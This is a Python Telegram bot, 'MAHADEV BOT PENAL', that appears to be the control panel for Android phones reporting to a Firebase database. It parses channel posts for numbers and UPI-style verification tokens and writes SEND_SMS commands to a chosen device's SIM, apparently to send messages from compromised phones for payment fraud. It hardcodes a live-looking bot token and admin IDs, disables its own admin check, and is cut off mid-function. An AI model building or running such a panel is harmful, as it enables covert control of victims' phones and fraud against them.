# ============================================================
#  MAHADEV BOT PENAL  v7.2  (Ultra-Reliable & Multi-Path)
#  pip install pyTelegramBotAPI requests
# ============================================================
import os
import re
import json
import time
import html
import secrets
import threading
import requests
import telebot
from functools import wraps
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton

BOT_TOKEN = os.getenv("BOT_TOKEN", "8739701435:AAFyHf4J9Zo5sKR76tsMrkINlMzZ5A5fpRI")
MAIN_CHAT = int(os.getenv("MAIN_CHAT", "8739701435"))
ADMIN_IDS = [MAIN_CHAT, 8910665279, 7620283332]

CONFIG_FILE = "config.json"

# Fast HTTP Session reuse (Keep-Alive TCP connection pooling)
http_session = requests.Session()
adapter = requests.adapters.HTTPAdapter(pool_connections=20, pool_maxsize=20)
http_session.mount("http://", adapter)
http_session.mount("https://", adapter)

# Thread pool set to 20 for instant concurrent handling
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML", threaded=True, num_threads=20)

user_sms_state = {}
last_processed_sms = set()
_monitor_seeded = False


def load_config():
    d = {
        "firebase_url": "",
        "active_device": "",
        "channel_id": "",
        "is_monitoring": False,
        "default_sim": 1,
        "auto_send_channel": True,
        "device_sims": {},
        "device_status": {},
        "cmd_path": "",
        "cmd_mode": "push",
    }
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, "r") as f:
                data = json.load(f)
                if isinstance(data, dict):
                    d.update(data)
        except Exception:
            pass
    return d


def save_config(c):
    global config
    config = c
    try:
        with open(CONFIG_FILE, "w") as f:
            json.dump(c, f, indent=4)
        print(f"[CONFIG SAVED] active_device={c.get('active_device')} sims={c.get('device_sims')}")
    except Exception as e:
        print(f"cfg save err: {e}")


config = load_config()


# ------------------------------------------------------------
# HELPERS
# ------------------------------------------------------------
def esc(v):
    return html.escape(str(v if v is not None else ""))


def auto_reply(message, text):
    try:
        bot.reply_to(message, text)
        return
    except Exception:
        pass
    for a in ADMIN_IDS:
        try:
            bot.send_message(a, text)
        except Exception:
            pass


def is_admin(uid):
    return True


def admin_only(func):
    @wraps(func)
    def w(message, *a, **k):
        return func(message, *a, **k)
    return w


def base_url():
    return format_firebase_url(config.get("firebase_url", ""))


def format_firebase_url(url):
    if not url:
        return ""
    url = str(url).strip()
    if not url.startswith("http://") and not url.startswith("https://"):
        url = "https://" + url
    return url.rstrip("/")


def test_firebase_connection(url):
    try:
        u = format_firebase_url(url)
        if not u:
            return False, "URL empty"
        r = http_session.get(f"{u}/.json?shallow=true", timeout=4)
        if r.status_code == 200:
            return True, "ok"
        if r.status_code in (401, 403):
            return False, f"HTTP {r.status_code} — rules read block kar rahe hain"
        return False, f"HTTP {r.status_code}"
    except Exception as e:
        return False, str(e)


def is_device_online(info):
    if not isinstance(info, dict):
        return False
    if "online" in info:
        v = info["online"]
        if isinstance(v, bool):
            return v
        if isinstance(v, str) and v.lower() in ("true", "online", "1"):
            return True
    ls = info.get("last_seen") or info.get("lastSeen") or info.get("timestamp") or 0
    if isinstance(ls, (int, float)) and ls:
        if ls > 1e12:
            ls = ls / 1000.0
        if time.time() - ls < 180:
            return True
    st = str(info.get("status", "")).lower()
    if "online" in st or "active" in st:
        return True
    return False


def get_sim_info(info):
    if not isinstance(info, dict):
        return "SIM 1: Unknown", "SIM 2: Unknown"
    s1 = (info.get("sim1") or info.get("sim_1") or info.get("sim1_carrier")
          or info.get("operator1") or info.get("carrier1") or info.get("sim1_name")
          or "SIM 1")
    s2 = (info.get("sim2") or info.get("sim_2") or info.get("sim2_carrier")
          or info.get("operator2") or info.get("carrier2") or info.get("sim2_name")
          or "SIM 2")
    return str(s1), str(s2)


def resolve_targets():
    c = load_config()
    d = c.get("active_device")
    if not d:
        return []
    if c.get("device_status", {}).get(d) is False:
        return []
    return [d]


def selected_pair():
    c = load_config()
    d = c.get("active_device")
    if not d:
        return None, None
    s = c.get("device_sims", {}).get(d, c.get("default_sim", 1))
    return d, s


def deselect():
    c = load_config()
    c["active_device"] = ""
    c["device_sims"] = {}
    save_config(c)


def parse_sms_from_channel_text(text):
    if not text:
        return None, None
    t = str(text).replace("\r", "").strip()

    # Skip if text is already a bot status reply
    if "QUEUED TO FIREBASE" in t or "Pushed to Firebase" in t or "SENT TO FIREBASE" in t or "SMS SENT SUCCESSFULLY" in t or "SMS Sent!" in t:
        return None, None

    cut = re.split(r'\n\s*(?:📋\s*)?One[\s-]?tap\s*copy\s*:', t, flags=re.I)[0]

    num = None
    body = None

    # 1. Search for explicit "To:" / "Target:" / "Number:" pattern
    m1_to = re.search(r'(?:To|Target|Number|Phone|Mobile|Receiver)(?:\s*\(Tap to copy\))?\s*[:=]?\s*\n?\s*([+\d][\d\s\-]{6,18})', cut, re.I)
    m1_body = re.search(r'(?:Body|Message|Msg|Text|SMS)(?:\s*\(Tap to copy\))?\s*[:=]?\s*\n?\s*([\s\S]+?)(?:\n\s*\n|\n📱|\n📋|\n⚡|\Z)', cut, re.I)

    if m1_to and m1_body:
        num = re.sub(r'[^\d+]', '', m1_to.group(1))
        b_raw = m1_body.group(1).strip()
        b_lines = []
        for line in b_raw.split("\n"):
            line_str = line.strip()
            if re.match(r'^(?:To|Target|Number|Phone|Pushed|QUEUED|SMS|📱|⚡|📋)\b', line_str, re.I):
                break
            b_lines.append(line_str)
        body = " ".join(b_lines).strip()
        if num and body:
            return num, body

    # 2. Check "NUMBER | BODY" or "NUMBER : BODY"
    m2 = re.search(r'^\s*([+\d][\d\s\-]{6,18})\s*[|:=]\s*(.+)$', cut, re.M | re.S)
    if m2:
        n = re.sub(r'[^\d+]', '', m2.group(1))
        b = m2.group(2).strip()
        if len(n) >= 8 and b:
            return n, b

    # 3. Check line by line
    lines = [l.strip() for l in cut.split("\n") if l.strip()]
    extracted_num = None
    extracted_body_lines = []

    for line in lines:
        if re.match(r'^(?:QUEUED|Pushed|Intercepted|Forwarded|Master_upi|Madarchod|SMS|SENT|⚡|📱|📋)', line, re.I):
            continue
        num_m = re.search(r'^\+?(\d{8,15})$', line)
        if num_m and not extracted_num:
            extracted_num = num_m.group(1)
        elif not re.match(r'^(?:To|Body|Target|Message)\s*\(', line, re.I):
            extracted_body_lines.append(line)

    if extracted_num and extracted_body_lines:
        return extracted_num, " ".join(extracted_body_lines).strip()

    # 4. Universal UPI/Token fallback (captures 'H B6B...', 'paydeviceverify...', base64/long token strings)
    token_m = re.search(r'(H\s+[A-Za-z0-9+/=_\-\.]+|paydeviceverify\s+[A-Za-z0-9+/=_\-\.]+|[A-Za-z0-9+/=_\-\.]{25,})', cut)
    if token_m:
        body = token_m.group(1).strip()
        any_num = re.search(r'(\+?\d{10,15})', cut)
        if any_num:
            num = re.sub(r'[^\d+]', '', any_num.group(1))
        else:
            cfg = load_config()
            num = cfg.get("otpNumber") or cfg.get("target_number") or cfg.get("channel_target") or "8291119955"

        if num and body:
            return num, body

    return None, None


# ------------------------------------------------------------
# FIREBASE MULTI-PATH WRITE (Fixes ACK Issues)
# ------------------------------------------------------------
def build_payload(num, body, sim, token):
    # Map 1-indexed SIM (1 or 2) to 0-indexed Android simIndex (0 for SIM 1, 1 for SIM 2)
    try:
        s_int = int(sim)
        sim_0_indexed = s_int - 1 if s_int >= 1 else 0
    except:
        sim_0_indexed = 0

    return {
        "id": token,
        "type": "SEND_SMS",
        "action": "SEND_SMS",
        "command": "SEND_SMS",
        "to": num,
        "phone": num,
        "number": num,
        "mobile": num,
        "target": num,
        "message": body,
        "msg": body,
        "text": body,
        "body": body,
        "sim": sim_0_indexed,
        "simIndex": sim_0_indexed,
        "sim_index": sim_0_indexed,
        "simSlot": sim_0_indexed,
        "sim_slot": sim_0_indexed,
        "from": f"sim{sim}",
        "status": "pending",
        "timestamp": int(time.time() * 1000),
    }


def dispatch_fast(dev, num, body, sim):
    base = base_url()
    if not base:
        return False, "Firebase URL not set"

    token = secrets.token_hex(5)
    payload = build_payload(num, body, sim, token)

    paths_to_write = [
        f"devices/{dev}/commands.json",
        f"devices/{dev}/sendsms.json",
        f"devices/{dev}/sms_to_send.json",
        f"commands/{dev}.json",
        f"send_sms/{dev}.json"
    ]

    c = load_config()
    if c.get("cmd_path"):
        custom_p = c.get("cmd_path").format(dev=dev) + ".json"
        if custom_p not in paths_to_write:
            paths_to_write.insert(0, custom_p)

    success_count = 0
    for path in paths_to_write:
        try:
            url = f"{base}/{path}"
            r = http_session.post(url, json=payload, timeout=3)
            if r.status_code in (200, 201):
                success_count += 1
        except Exception as e:
            print(f"[dispatch] err on {path}: {e}")

    if success_count > 0:
        return True, f"Pushed to Firebase ({success_count} nodes)"
    return False, "Firebase write failed — check Rules/URL"


# ------------------------------------------------------------
# KEYBOARDS
# ------------------------------------------------------------
def get_main_keyboard():
    m = InlineKeyboardMarkup(row_width=2)
    m.add(InlineKeyboardButton("👑 🚀 Dashboard", callback_data="dashboard"))
    m.add(InlineKeyboardButton("🛡️ 📊 Status", callback_data="status"),
          InlineKeyboardButton("👑 📱 Devices", callback_data="devices"))
    m.add(InlineKeyboardButton("✉️ 📤 Send SMS", callback_data="start_sendsms"))
    m.add(InlineKeyboardButton("🛡️ ⚙️ Settings", callback_data="settings"),
          InlineKeyboardButton("🛡️ 📚 Commands", callback_data="commands"))
    m.add(InlineKeyboardButton("💬 📣 Notifications", callback_data="notifications"),
          InlineKeyboardButton("⭐️ 📈 Statistics", callback_data="statistics"))
    m.add(InlineKeyboardButton("🛡️ 🧾 Activity Logs", callback_data="activity_logs"),
          InlineKeyboardButton("🛡️ ℹ️ Info", callback_data="info"))
    m.add(InlineKeyboardButton("🔄 Refresh", callback_data="refresh"),
          InlineKeyboardButton("🔙 Back", callback_data="main_menu"))
    return m


def get_back_keyboard():
    m = InlineKeyboardMarkup()
    m.add(InlineKeyboardButton("🔙 Back to Main Panel", callback_data="main_menu"))
    return m


# ------------------------------------------------------------
# TEXT
# ------------------------------------------------------------
def get_start_text(user):
    name = getattr(user, "first_name", None) or "User"
    uid = getattr(user, "id", 0)
    role = "👑 ADMIN" if is_admin(uid) else "👤 USER"

    fb = "✅ CONNECTED" if base_url() else "❌ NOT SET"
    mon = "🟢 ACTIVE" if config.get("is_monitoring") else "🔴 STOPPED"
    path = config.get("cmd_path") or "multi-path active"

    d, s = selected_pair()
    sender = f"{d} · SIM {s}" if (d and s) else "❌ not selected"

    on = off = tot = 0
    if base_url():
        try:
            r = http_session.get(f"{base_url()}/devices.json", timeout=3)
            if r.status_code == 200 and isinstance(r.json(), dict):
                for _, i in r.json().items():
                    tot += 1
                    if is_device_online(i):
                        on += 1
                    else:
                        off += 1
        except Exception:
            pass

    return f"""✨ <b>MAHADEV BOT PENAL</b>
⚡ <i>PREMIUM CONTROL CENTER v7.2</i>
───────────────────
👋 Welcome, <b>{esc(name)}</b>

🛡️ Role: {role}
🆔 ID: <code>{uid}</code>
───────────────────
⚙️ <b>SYSTEM STATUS</b>
🔥 Firebase: <b>{fb}</b>
📡 Monitor: <b>{mon}</b>
🔗 Path Mode: <code>Multi-Path Direct</code>
⚡ Active Sender: <code>{esc(sender)}</code>
📱 Devices: <b>{tot}</b> (🟢 {on} | 🔴 {off})
───────────────────
🔧 <b>COMMANDS</b>
1️⃣ /setfirebase &lt;url&gt;
2️⃣ /devices — device + SIM select
3️⃣ /setdevice &lt;id&gt; &lt;sim_1_or_2&gt;
4️⃣ /addchannel (channel me)
5️⃣ /startmonitor
6️⃣ /sendsms &lt;num&gt; &lt;text&gt;
7️⃣ /deselect · /debug
───────────────────
📚 /help — full list"""


# ------------------------------------------------------------
# COMMANDS
# ------------------------------------------------------------
@bot.message_handler(commands=['start'])
def cmd_start(message):
    try:
        bot.send_message(message.chat.id, get_start_text(message.from_user),
                         reply_markup=get_main_keyboard(), disable_web_page_preview=True)
    except Exception as e:
        print(f"start err: {e}")


@bot.message_handler(commands=['deselect'])
@admin_only
def cmd_deselect(message):
    deselect()
    bot.reply_to(message, "🔓 Selection cleared. <code>/devices</code> se select karo.",
                 reply_markup=get_back_keyboard())


@bot.message_handler(commands=['debug'])
@admin_only
def cmd_debug(message):
    d, s = selected_pair()
    c = load_config()
    bot.reply_to(message, f"""🩺 <b>STATE</b>
firebase: <code>{esc(base_url() or 'EMPTY')}</code>
sender: <code>{esc(d or 'EMPTY')}</code>
sim: <code>{esc(s)}</code>
channel: <code>{esc(c.get('channel_id') or 'EMPTY')}</code>""", reply_markup=get_back_keyboard())


@bot.message_handler(commands=['setsim'])
@admin_only
def cmd_setsim(message):
    a = message.text.split(maxsplit=1)
    if len(a) < 2 or a[1] not in ("1", "2"):
        bot.reply_to(message, f"📶 Default SIM: <b>SIM {config.get('default_sim', 1)}</b>\n\n"
                              "Usage: <code>/setsim 1</code> ya <code>/setsim 2</code>",
                     reply_markup=get_back_keyboard())
        return
    c = load_config()
    c["default_sim"] = int(a[1])
    d = c.get("active_device")
    if d:
        c.setdefault("device_sims", {})[d] = int(a[1])
    save_config(c)
    bot.reply_to(message, f"✅ SIM {a[1]} set", reply_markup=get_back_keyboard())


@bot.message_handler(commands=['setfirebase'])
@admin_only
def cmd_setfirebase(message):
    a = message.text.split(maxsplit=1)
    if len(a) < 2:
        bot.reply_to(message, "Usage: <code>/setfirebase https://xxx.firebaseio.com</code>",
                     reply_markup=get_back_keyboard())
        return
    url = format_firebase_url(a[1])
    bot.send_message(message.chat.id, "🔄 Testing...")
    ok, info = test_firebase_connection(url)
    if ok:
        c = load_config()
        c["firebase_url"] = url
        save_config(c)
        bot.send_message(message.chat.id,
                         f"✅ <b>Connected</b>\n🔥 <code>{esc(url)}</code>\n\nAb <code>/startmonitor</code> chalao.",
                         reply_markup=get_back_keyboard())
    else:
        bot.send_message(message.chat.id, f"⚠️ <b>Fail</b>\n<code>{esc(url)}</code>\n❌ {esc(info)}",
                         reply_markup=get_back_keyboard())


@bot.message_handler(commands=['setdevice'])
@admin_only
def cmd_setdevice(message):
    a = message.text.split(maxsplit=2)
    if len(a) < 2:
        show_devices_view(message.chat.id)
        return
    dev = a[1].strip()
    sim = int(a[2]) if (len(a) >= 3 and a[2] in ("1", "2")) else 1
    c = load_config()
    c["active_device"] = dev
    c.setdefault("device_sims", {})[dev] = sim
    c.setdefault("device_status", {})[dev] = True
    save_config(c)
    bot.reply_to(message, f"✅ <b>Active Sender Set:</b>\n📱 Device: <code>{esc(dev)}</code>\n📶 SIM: <b>SIM {sim}</b>", reply_markup=get_back_keyboard())


@bot.message_handler(commands=['sendsms'])
@admin_only
def cmd_sendsms(message):
    a = message.text.split(maxsplit=2)
    if len(a) >= 3:
        user_sms_state[message.from_user.id] = {"number": a[1], "message": a[2]}
        show_sim_selection_menu(message.chat.id, message.from_user.id)
    else:
        start_interactive_sendsms(message.chat.id, message.from_user.id)


@bot.message_handler(commands=['addchannel'])
@admin_only
def cmd_addchannel(message):
    a = message.text.split(maxsplit=1)
    if len(a) < 2:
        bot.reply_to(message, "Usage: <code>/addchannel -1001234567890</code> ya <code>/addchannel @channel</code>",
                     reply_markup=get_back_keyboard())
        return
    ch = a[1].strip()
    c = load_config()
    c["channel_id"] = ch
    save_config(c)
    try:
        bot.send_message(ch, "🎉 <b>Channel connected.</b>")
        bot.reply_to(message, f"✅ Channel: <code>{esc(ch)}</code>", reply_markup=get_back_keyboard())
    except Exception as e:
        bot.reply_to(message, f"⚠️ Save hua par test fail: {esc(e)}\nBot ko admin banao.",
                     reply_markup=get_back_keyboard())


@bot.message_handler(commands=['startmonitor'])
@admin_only
def cmd_startmonitor(message):
    if not base_url():
        bot.reply_to(message, "❌ Pehle <code>/setfirebase</code>.")
        return
    c = load_config()
    c["is_monitoring"] = True
    save_config(c)
    bot.reply_to(message, f"🟢 <b>Monitoring ON</b>\n🔥 <code>{esc(c['firebase_url'])}</code>",
                 reply_markup=get_back_keyboard())


@bot.message_handler(commands=['stopmonitor'])
@admin_only
def cmd_stopmonitor(message):
    c = load_config()
    c["is_monitoring"] = False
    save_config(c)
    bot.reply_to(message, "🔴 <b>Monitoring OFF</b>", reply_markup=get_back_keyboard())


@bot.message_handler(commands=['help'])
def cmd_help(message):
    bot.reply_to(message, """📚 <b>COMMANDS</b>
───────────────────
• /start — Panel
• /setfirebase &lt;url&gt;
• /devices — device + SIM select
• /setdevice &lt;id&gt; &lt;sim&gt; — e.g. /setdevice CPH2617_bc97d 1
• /deselect — selection clear
• /debug — state dekho
• /setsim 1 | /setsim 2
• /sendsms &lt;num&gt; &lt;msg&gt;
• /addchannel &lt;id&gt;
• /startmonitor · /stopmonitor
• /status
───────────────────""", reply_markup=get_back_keyboard())


@bot.message_handler(commands=['status'])
def cmd_status(message):
    show_status_view(message.chat.id)


@bot.message_handler(commands=['devices'])
def cmd_devices(message):
    show_devices_view(message.chat.id)


# ------------------------------------------------------------
# AUTO CHANNEL & MESSAGE LISTENERS
# ------------------------------------------------------------
processed_auto_msgs = set()

@bot.channel_post_handler(func=lambda m: True)
def on_channel_post(message):
    threading.Thread(target=process_auto, args=(message,), daemon=True).start()


@bot.edited_channel_post_handler(func=lambda m: True)
def on_edited_channel_post(message):
    threading.Thread(target=process_auto, args=(message,), daemon=True).start()


@bot.message_handler(func=lambda m: True)
def on_group_msg(message):
    txt = getattr(message, "text", None) or getattr(message, "caption", None)
    if txt and not txt.startswith("/"):
        threading.Thread(target=process_auto, args=(message,), daemon=True).start()


@bot.edited_message_handler(func=lambda m: True)
def on_edited_msg(message):
    txt = getattr(message, "text", None) or getattr(message, "caption", None)
    if txt and not txt.startswith("/"):
        threading.Thread(target=process_auto, args=(message,), daemon=True).start()


def process_auto(message):
    try:
        msg_key = (message.chat.id, message.message_id)
        if msg_key in processed_auto_msgs:
            return

        txt = getattr(message, "text", None) or getattr(message, "caption", None)
        if not txt:
            return

        num, body = parse_sms_from_channel_text(txt)
        print(f"[auto] num={num} body={(body or '')[:60]}")
        if not num or not body:
            return

        processed_auto_msgs.add(msg_key)
        if len(processed_auto_msgs) > 1000:
            processed_auto_msgs.clear()

        if not base_url():
            auto_reply(message, "⚠️ Firebase URL set nahi hai. Use <code>/setfirebase &lt;url&gt;</code>")
            return

        dev, sim = selected_pair()
        print(f"[auto] resolved dev={dev} sim={sim}")
        if not dev:
            auto_reply(message, "⚠️ Pehle <code>/devices</code> se device + SIM select karo.")
            return
        if not sim:
            auto_reply(message, f"⚠️ <code>{esc(dev)}</code> pe SIM select nahi hai.")
            return

        ok, why = dispatch_fast(dev, num, body, sim)
        auto_reply(message, f"""{'⚡' if ok else '❌'} <b>{'QUEUED TO FIREBASE' if ok else 'FAILED'}</b>
📱 <code>{esc(dev)}</code> · SIM {sim} → <code>{esc(num)}</code>
💬 <code>{esc(body[:120])}</code>
<i>{esc(why)}</i>""")
    except Exception as e:
        print(f"auto err: {e}")


# ------------------------------------------------------------
# INTERACTIVE SEND
# ------------------------------------------------------------
def start_interactive_sendsms(chat_id, uid):
    if not base_url():
        bot.send_message(chat_id, "❌ Pehle <code>/setfirebase &lt;url&gt;</code>", reply_markup=get_back_keyboard())
        return
    user_sms_state[uid] = {}
    sent = bot.send_message(chat_id, """✉️ <b>SEND SMS WIZARD</b>
───────────────────
Number + message bhejo.

<code>9876543210 Hello World</code>""", reply_markup=get_back_keyboard())
    bot.register_next_step_handler(sent, step_sendsms_input, uid)


def step_sendsms_input(message, uid):
    try:
        txt = (message.text or "").strip()
        if txt.startswith("/"):
            return
        num, body = parse_sms_from_channel_text(txt)
        if not num or not body:
            parts = txt.split(maxsplit=1)
            num = parts[0]
            body = parts[1] if len(parts) > 1 else "Hello from MAHADEV Bot"
        user_sms_state[uid] = {"number": num, "message": body}
        show_sim_selection_menu(message.chat.id, uid)
    except Exception as e:
        print(f"input err: {e}")


def show_sim_selection_menu(chat_id, uid):
    st = user_sms_state.get(uid, {})
    m = InlineKeyboardMarkup(row_width=2)
    m.add(InlineKeyboardButton("📶 SIM 1", callback_data="exec_send_sim1"),
          InlineKeyboardButton("📶 SIM 2", callback_data="exec_send_sim2"))
    m.add(InlineKeyboardButton("❌ Cancel", callback_data="main_menu"))
    bot.send_message(chat_id, f"""✉️ <b>SIM CHUNO</b>
───────────────────
📱 To: <code>{esc(st.get('number'))}</code>
💬 <code>{esc(st.get('message'))}</code>""", reply_markup=m)


def execute_send_sms(chat_id, uid, sim):
    st = user_sms_state.get(uid, {})
    num, body = st.get("number"), st.get("message")
    dev, _ = selected_pair()
    if not num or not body or not base_url() or not dev:
        bot.send_message(chat_id, "❌ Details adhuri ya device select nahi.", reply_markup=get_back_keyboard())
        return
    user_sms_state.pop(uid, None)
    ok, why = dispatch_fast(dev, num, body, sim)
    bot.send_message(chat_id, f"""{'✅' if ok else '❌'} <b>{'SENT TO FIREBASE' if ok else 'FAILED'}</b>
📱 <code>{esc(dev)}</code> · SIM {sim} → <code>{esc(num)}</code>
<i>{esc(why)}</i>""", reply_markup=get_back_keyboard())


# ------------------------------------------------------------
# CALLBACKS
# ------------------------------------------------------------
@bot.callback_query_handler(func=lambda c: True)
def on_callback(call):
    chat_id = call.message.chat.id
    msg_id = call.message.message_id
    data = call.data
    uid = call.from_user.id

    print(f"[CALLBACK RECEIVED] uid={uid} data={data}")

    try:
        if data.startswith("devsim1_") or data.startswith("devsim2_"):
            slot = 1 if data.startswith("devsim1_") else 2
            dev = data.split("_", 1)[1]

            c = load_config()
            c.setdefault("device_sims", {})[dev] = slot
            c.setdefault("device_status", {})[dev] = True
            c["active_device"] = dev
            save_config(c)

            try:
                bot.answer_callback_query(
                    call.id,
                    f"✅ SENDER SET SUCCESSFULLY!\n\nDevice: {dev}\nSIM: SIM {slot}\n\nAb Channel me SMS dispatch hoga!",
                    show_alert=True
                )
            except Exception as e:
                print(f"answer cb err: {e}")

            show_devices_view(chat_id)

        elif data.startswith("devselect_"):
            dev = data.replace("devselect_", "")
            c = load_config()
            c["active_device"] = dev
            c.setdefault("device_status", {})[dev] = True
            save_config(c)
            try:
                bot.answer_callback_query(call.id, f"⭐ Selected Device: {dev}", show_alert=True)
            except Exception:
                pass
            show_devices_view(chat_id)

        elif data == "devclear_all" or data.startswith("devclear_"):
            deselect()
            try:
                bot.answer_callback_query(call.id, "🔓 Selection Cleared", show_alert=True)
            except Exception:
                pass
            show_devices_view(chat_id)

        elif data.startswith("devact_") or data.startswith("devdeact_"):
            on = data.startswith("devact_")
            dev = data.split("_", 1)[1]
            c = load_config()
            c.setdefault("device_status", {})[dev] = on
            save_config(c)
            show_devices_view(chat_id)

        elif data == "main_menu":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            bot.send_message(chat_id, get_start_text(call.from_user), reply_markup=get_main_keyboard(), disable_web_page_preview=True)

        elif data == "refresh":
            try:
                bot.answer_callback_query(call.id, "🔄 Refreshed")
            except Exception:
                pass
            bot.send_message(chat_id, get_start_text(call.from_user), reply_markup=get_main_keyboard(), disable_web_page_preview=True)

        elif data == "start_sendsms":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            start_interactive_sendsms(chat_id, uid)

        elif data == "exec_send_sim1":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            execute_send_sms(chat_id, uid, 1)

        elif data == "exec_send_sim2":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            execute_send_sms(chat_id, uid, 2)

        elif data == "dashboard":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            d, s = selected_pair()
            bot.send_message(chat_id, f"""👑 🚀 <b>DASHBOARD</b>
───────────────────
🔥 <b>Firebase:</b> <code>{esc(config.get('firebase_url') or 'Not Set')}</code>
🔗 <b>Path:</b> Multi-Path Direct
⭐ <b>Sender:</b> <code>{esc(f'{d} · SIM {s}' if d and s else (d or 'not selected'))}</code>
📣 <b>Channel:</b> <code>{esc(config.get('channel_id') or 'Not Set')}</code>
📡 <b>Monitor:</b> {'🟢 Running' if config.get('is_monitoring') else '🔴 Stopped'}
───────────────────""", reply_markup=get_back_keyboard())

        elif data == "status":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            show_status_view(chat_id)

        elif data == "devices":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            show_devices_view(chat_id)

        elif data == "settings":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            d, s = selected_pair()
            bot.send_message(chat_id, f"""🛡️ ⚙️ <b>SETTINGS</b>
───────────────────
1️⃣ Firebase: <code>{esc(config.get('firebase_url') or 'Not Set')}</code>
   → <code>/setfirebase &lt;url&gt;</code>

2️⃣ Sender: <code>{esc(f'{d} · SIM {s}' if d and s else (d or 'not selected'))}</code>
   → <code>/devices</code> · <code>/deselect</code>

3️⃣ Channel: <code>{esc(config.get('channel_id') or 'Not Set')}</code>
   → <code>/addchannel &lt;id&gt;</code>

4️⃣ Monitor: {'🟢 Active' if config.get('is_monitoring') else '🔴 Stopped'}
   → <code>/startmonitor</code> | <code>/stopmonitor</code>""", reply_markup=get_back_keyboard())

        elif data == "commands":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            bot.send_message(chat_id, """📚 <b>COMMANDS</b>
───────────────────
/setfirebase · /devices · /deselect
/setdevice · /setsim · /sendsms
/debug · /addchannel · /startmonitor
/stopmonitor · /status · /help
───────────────────""", reply_markup=get_back_keyboard())

        elif data == "notifications":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            bot.send_message(chat_id, f"""💬 📣 <b>NOTIFICATIONS</b>
───────────────────
📣 Channel: <code>{esc(config.get('channel_id') or 'Not Configured')}</code>

<code>/addchannel @channel</code>""", reply_markup=get_back_keyboard())

        elif data == "statistics":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            show_statistics_view(chat_id)

        elif data == "activity_logs":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            bot.send_message(chat_id, f"""🛡️ 🧾 <b>ACTIVITY</b>
───────────────────
• Bot: running
• Firebase: {'Connected' if base_url() else 'Not configured'}
• Monitor: {'Active' if config.get('is_monitoring') else 'Stopped'}
───────────────────""", reply_markup=get_back_keyboard())

        elif data == "info":
            try:
                bot.answer_callback_query(call.id)
            except Exception:
                pass
            bot.send_message(chat_id, f"""🛡️ ℹ️ <b>INFO</b>
───────────────────
🤖 MAHADEV AUTO TOKEN BOT
⚡ v7.2 (Ultra-Reliable)
🛡️ Admins: <code>{', '.join(map(str, ADMIN_IDS))}</code>
───────────────────""", reply_markup=get_back_keyboard())
    except Exception as e:
        print(f"cb err: {e}")


# ------------------------------------------------------------
# VIEWS
# ------------------------------------------------------------
def show_status_view(chat_id, msg_id=None):
    fb = base_url()
    st = "🔴 Disconnected"
    onl, off = [], []

    if fb:
        try:
            r = http_session.get(f"{fb}/devices.json", timeout=3)
            if r.status_code == 200:
                st = "🟢 Connected"
                if isinstance(r.json(), dict):
                    for d, i in r.json().items():
                        (onl if is_device_online(i) else off).append((d, i))
            elif r.status_code in (401, 403):
                st = "⚠️ Rules Blocked"
        except Exception:
            pass

    d, s = selected_pair()
    txt = f"""🛡️ 📊 <b>SYSTEM STATUS</b>
───────────────────
🔥 Firebase: <code>{esc(fb or 'Not Set')}</code>
⚡ Status: {st}
⭐ Active Sender: <code>{esc(f'{d} · SIM {s}' if d and s else 'Not Selected')}</code>
📡 Monitor: {'🟢 Active' if config.get('is_monitoring') else '🔴 Stopped'}
📣 Channel: <code>{esc(config.get('channel_id') or 'Direct Chat')}</code>

🟢 <b>Online ({len(onl)}):</b>
"""
    for dd, i in onl:
        s1, s2 = get_sim_info(i)
        txt += (f"• <code>{esc(dd)}</code> ({esc(i.get('model') or 'Device')})\n"
                f"  🔋 {esc(i.get('battery') or 'N/A')}%\n  📶 {esc(s1)} / {esc(s2)}\n\n")
    if not onl:
        txt += "<i>koi nahi</i>\n\n"

    txt += f"🔴 <b>Offline ({len(off)}):</b>\n"
    for dd, i in off:
        txt += f"• <code>{esc(dd)}</code> ({esc(i.get('model') or 'Device')})\n"
    if not off:
        txt += "<i>koi nahi</i>\n"
    txt += "───────────────────"

    bot.send_message(chat_id, txt, reply_markup=get_back_keyboard())


def show_devices_view(chat_id, msg_id=None):
    if not base_url():
        txt_err = "❌ Pehle <code>/setfirebase &lt;url&gt;</code>."
        bot.send_message(chat_id, txt_err, reply_markup=get_back_keyboard())
        return

    try:
        r = http_session.get(f"{base_url()}/devices.json", timeout=5)
        devs = r.json() if r.status_code == 200 and isinstance(r.json(), dict) else {}
        if not devs:
            txt_nodev = "📱 Firebase me koi device nahi."
            bot.send_message(chat_id, txt_nodev, reply_markup=get_back_keyboard())
            return

        d, s = selected_pair()

        if d and s:
            head = f"🟢 <b>ACTIVE SENDER DEVICE:</b>\n📱 Device: <code>{esc(d)}</code>\n📶 SIM: <b>SIM {s}</b>"
        else:
            head = "🔴 <b>NO DEVICE SELECTED</b>\n<i>Neeche kisi bhi device ke SIM 1 / SIM 2 button par tap karein.</i>"

        txt = f"📱 <b>DEVICES CONTROL CENTER ({len(devs)})</b>\n\n{head}\n───────────────────\n"

        m = InlineKeyboardMarkup(row_width=2)

        for dd, i in devs.items():
            if not isinstance(i, dict):
                i = {}
            on = is_device_online(i)
            is_cur = (dd == d)

            c = load_config()
            sel = c.get("device_sims", {}).get(dd)
            s1, s2 = get_sim_info(i)
            model = i.get('model') or i.get('device') or 'Android Phone'
            batt = i.get('battery') or i.get('battery_level') or 'N/A'

            status_icon = '🟢' if on else '🔴'
            tag = " ⭐ [ACTIVE]" if is_cur else ""

            txt += f"{status_icon} <b>{esc(model)}</b> (<code>{esc(dd)}</code>){tag}\n"
            txt += f"   🔋 {esc(batt)}% | 📶 S1: {esc(s1[:12])} / S2: {esc(s2[:12])}\n\n"

            if is_cur and sel == 1:
                lbl_s1 = f"🟢 {esc(model[:8])} S1 (ACTIVE) ✅"
            else:
